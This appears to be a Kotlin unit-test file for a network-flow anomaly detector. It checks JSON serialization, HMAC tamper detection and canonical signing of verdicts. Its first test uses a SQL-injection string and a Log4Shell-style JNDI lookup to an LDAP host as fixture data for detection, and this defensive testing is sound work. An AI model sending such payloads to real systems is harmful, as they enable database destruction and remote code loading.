package com.saki.telemetry.engine

import com.saki.telemetry.core.InMemoryHmacSigner
import com.saki.telemetry.core.SakCryptoVault
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SerializationRoundTripTest {

    private val json = Json { ignoreUnknownKeys = true }

    @Test
    fun flowAnomalyVerdict_jsonRoundTripPreservesFieldsAndVerifiesHmac() {
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector()
        val payload = FlowTelemetryPayload(
            flowId = "RT-1'; DROP TABLE x; --",
            sourceIp = "172.16.99.104",
            destinationIp = "10.0.1.25",
            destinationPort = 8443,
            protocol = "TCP",
            payloadBytes = "POST /rpc \${jndi:ldap://198.51.100.42:1389/Exploit}".toByteArray(),
            timestampEpochMs = 1_760_000_000_000L
        )
        val enriched = detector.evaluateFlowSync(payload).copy(
            iocArtifacts = listOf(
                IocArtifact("DESER_GADGET", "\${jndi:ldap://198.51.100.42:1389/Exploit}", "HIGH"),
                IocArtifact("EMBEDDED_IP", "198.51.100.42", "MEDIUM")
            )
        )
        val verdict = vault.signVerdict(enriched)

        val encoded = json.encodeToString(verdict)
        val decoded = json.decodeFromString<FlowAnomalyVerdict>(encoded)

        assertEquals(verdict, decoded)
        assertTrue(vault.verifyVerdict(decoded))
    }

    @Test
    fun canonicalSigning_detectsTamperingOfEverySingleSecurityRelevantField_SAK001() {
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val baseline = vault.signVerdict(
            FlowAnomalyVerdict(
                flowId = "FLOW-TAMPER-1",
                sourceIp = "10.0.4.18",
                destinationIp = "10.0.1.44",
                destinationPort = 4444,
                protocol = "TCP",
                severityScore = 7.4f,
                shannonEntropy = 4.12f,
                threatTier = ThreatTier.ELEVATED,
                primaryVector = "Restricted Port Policy Match",
                explanation = "Flow targeted policy-restricted port 4444/TCP.",
                hikariRestrictedPortMatch = true,
                sensorFaultDetected = false,
                isSimulated = true,
                validationWarnings = listOf("Warning A"),
                iocArtifacts = listOf(IocArtifact("HIKARI_PORT", "4444/TCP", "HIGH")),
                evidenceSignature = "",
                signingKeyAlias = "",
                detectorEngineId = "saki-engine-v1",
                evaluatedAtEpochMs = 1_760_000_000_000L
            )
        )
        assertTrue(vault.verifyVerdict(baseline))

        val mutations: List<Pair<String, FlowAnomalyVerdict>> = listOf(
            "flowId" to baseline.copy(flowId = "FLOW-TAMPER-2"),
            "sourceIp" to baseline.copy(sourceIp = "10.0.4.19"),
            "destinationIp" to baseline.copy(destinationIp = "10.0.1.45"),
            "destinationPort" to baseline.copy(destinationPort = 443),
            "protocol" to baseline.copy(protocol = "UDP"),
            "severityScore" to baseline.copy(severityScore = 1.0f),
            "shannonEntropy" to baseline.copy(shannonEntropy = 0.5f),
            "threatTier" to baseline.copy(threatTier = ThreatTier.BASELINE),
            "primaryVector" to baseline.copy(primaryVector = "Benign Traffic"),
            "explanation" to baseline.copy(explanation = "Altered analyst explanation"),
            "hikariRestrictedPortMatch" to baseline.copy(hikariRestrictedPortMatch = false),
            "sensorFaultDetected" to baseline.copy(sensorFaultDetected = true),
            "isSimulated" to baseline.copy(isSimulated = false),
            "validationWarnings" to baseline.copy(validationWarnings = listOf("Warning B")),
            "validationWarnings-cleared" to baseline.copy(validationWarnings = emptyList()),
            "iocArtifacts" to baseline.copy(iocArtifacts = listOf(IocArtifact("HIKARI_PORT", "80/TCP", "LOW"))),
            "iocArtifacts-cleared" to baseline.copy(iocArtifacts = emptyList()),
            "signingKeyAlias" to baseline.copy(signingKeyAlias = "other_alias"),
            "detectorEngineId" to baseline.copy(detectorEngineId = "forged-engine"),
            "evaluatedAtEpochMs" to baseline.copy(evaluatedAtEpochMs = baseline.evaluatedAtEpochMs + 1L)
        )

        for ((fieldName, tampered) in mutations) {
            assertFalse(
                "SAK-001 regression: mutating '$fieldName' MUST invalidate verdict signature",
                vault.verifyVerdict(tampered)
            )
        }
    }

    @Test
    fun canonicalSigningBytes_preventsDelimiterCollisionAndNormalizesSignedZero_SAK004() {
        val base = FlowAnomalyVerdict(
            flowId = "A|B",
            sourceIp = "C",
            destinationIp = "10.0.0.2",
            destinationPort = 443,
            protocol = "TCP",
            severityScore = 0.0f,
            shannonEntropy = -0.0f,
            threatTier = ThreatTier.BASELINE,
            primaryVector = "X|Y",
            explanation = "Z",
            hikariRestrictedPortMatch = false,
            sensorFaultDetected = false,
            evidenceSignature = "",
            signingKeyAlias = "alias_v1",
            evaluatedAtEpochMs = 1_760_000_000_000L
        )

        // Delimiter boundary shift must produce distinct canonical bytes
        val shiftedFlowAndIp = base.copy(flowId = "A", sourceIp = "B|C")
        assertFalse(
            "Length-prefixed encoding must prevent flowId/sourceIp delimiter collision",
            base.canonicalSigningBytes().contentEquals(shiftedFlowAndIp.canonicalSigningBytes())
        )

        val shiftedVectorAndExplanation = base.copy(primaryVector = "X", explanation = "Y|Z")
        assertFalse(
            "Length-prefixed encoding must prevent primaryVector/explanation delimiter collision",
            base.canonicalSigningBytes().contentEquals(shiftedVectorAndExplanation.canonicalSigningBytes())
        )

        // IEEE 754 -0.0f and +0.0f must canonicalize identically
        val positiveZero = base.copy(severityScore = -0.0f, shannonEntropy = 0.0f)
        assertArrayEquals(base.canonicalSigningBytes(), positiveZero.canonicalSigningBytes())
    }
}
